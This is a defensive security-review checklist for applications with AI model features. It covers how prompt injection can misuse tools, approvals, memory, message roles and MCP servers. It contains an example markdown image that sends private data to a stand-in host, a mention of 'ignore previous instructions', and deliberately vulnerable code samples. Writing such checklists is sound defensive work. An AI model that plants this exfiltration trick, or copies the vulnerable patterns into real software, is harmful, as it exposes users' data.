# AI Features — Verify

## Checks

**1. Tools that trust the model for authorization.** Does a tool take the user, tenant, role or price from the
model's arguments, or act with the service's own rights? Identity must come from the session, and the tool must
check that this person may do this. A sentence in the prompt is not a check.

**2. Tools that are too powerful.** Is there an open-ended tool, such as any shell command, any SQL, any URL or
any file, where someone other than the user can put text in the context, or where the user should not have that
power? A tool limited to what the user may do anyway is fine.

**3. Output used as code.** Does output reach a shell, `eval`, SQL, a template, a file path or a URL without the
same protection that a user's own input would need?

**4. Output shown to people.** Two different flaws:
- It is put into a page as HTML without encoding or sanitizing.
- It can carry data out. If the context holds private data **and** someone else's text, an image such as
  `![x](https://other.example/?d=...)` sends that data as soon as the page loads, with no click. A sanitizer
  against scripts does not help when it lets images through. Links need a click and are weaker.

**5. Approval that can be bypassed.** Is approval for a harmful action only asked for in the prompt, taken from
the model's own output, given once for later calls, or not bound to the exact arguments that then run? Does an
unknown tool or a failed check let the action go ahead?

**6. Data mixed between people.** Does retrieval, cache or memory return another user's or tenant's data to the
model? The filter must be in the query, not in the prompt. Secrets in a prompt count as readable by its users.

**7. Poisoned memory.** Can one person store text that later steers the model for someone else?

**8. Trusted history.** Are messages from the browser accepted with a `system`, `assistant` or `tool` role?

**9. MCP.** The specification says that servers must not accept tokens that were not issued for them, and must
not use sessions for authentication. Check also: a server that listens on the network without authentication, a
proxy that skips consent for each client, a client that starts a server from a command in untrusted config
without showing it, and a `localhost` server without a check of the `Origin` or `Host` header.

## Not a finding

- The user can make the model say something odd, or reveal a prompt that holds no secret
- Missing input filter, "ignore previous instructions" protection or second model, by itself
- A read-only tool over public data
- Output shown as plain text, or encoded before it goes into the page

## Vulnerable and safe

```javascript
// VULNERABLE: the model writes the query, and it runs with the application's full rights
const { sql } = await model.ask(question)
return db.query(sql)

// SAFE: the model picks from fixed reports; code adds the tenant
const { report, month } = await model.ask(question)
if (!Object.hasOwn(REPORTS, report) || !/^\d{4}-\d{2}$/.test(month)) throw new Error('unknown report')
return db.query(REPORTS[report], [session.tenantId, month])
```

```python
# VULNERABLE: the model itself says whether a person approved
if reply["approved"]:
    send_payment(reply["amount"], reply["account"])

# SAFE: a person approves exactly this payment, outside the conversation
approval = approvals.take(user_id, action="payment", amount=amount, account=account)
if approval is None:
    raise PermissionError("needs approval")
send_payment(amount, account)
```

## Finding format

Give the line where the output **takes effect** without the missing check: the tool body, the query, the
renderer.

```markdown
### [FINDING] Descriptive name (path/to/file.ext:42)
**Confidence:** high
- **Weakness**: [which check above]
- **Whose text steers the model**: [the user / another person, and how it gets into the context]
- **Evidence**: [source → model call → output → effect, with line numbers]
- **Result**: [what they gain that they could not do already]
- **Remediation**: [the check in code, not a change of the prompt]
```

Challenge/Trace and the severity rating use **Whose text steers the model** and **Result**.

Confidence: `high` when the source, the effect and the missing check are all in the code, `medium` when one
depends on an unseen service, `low` when it is unclear whose text reaches the model.
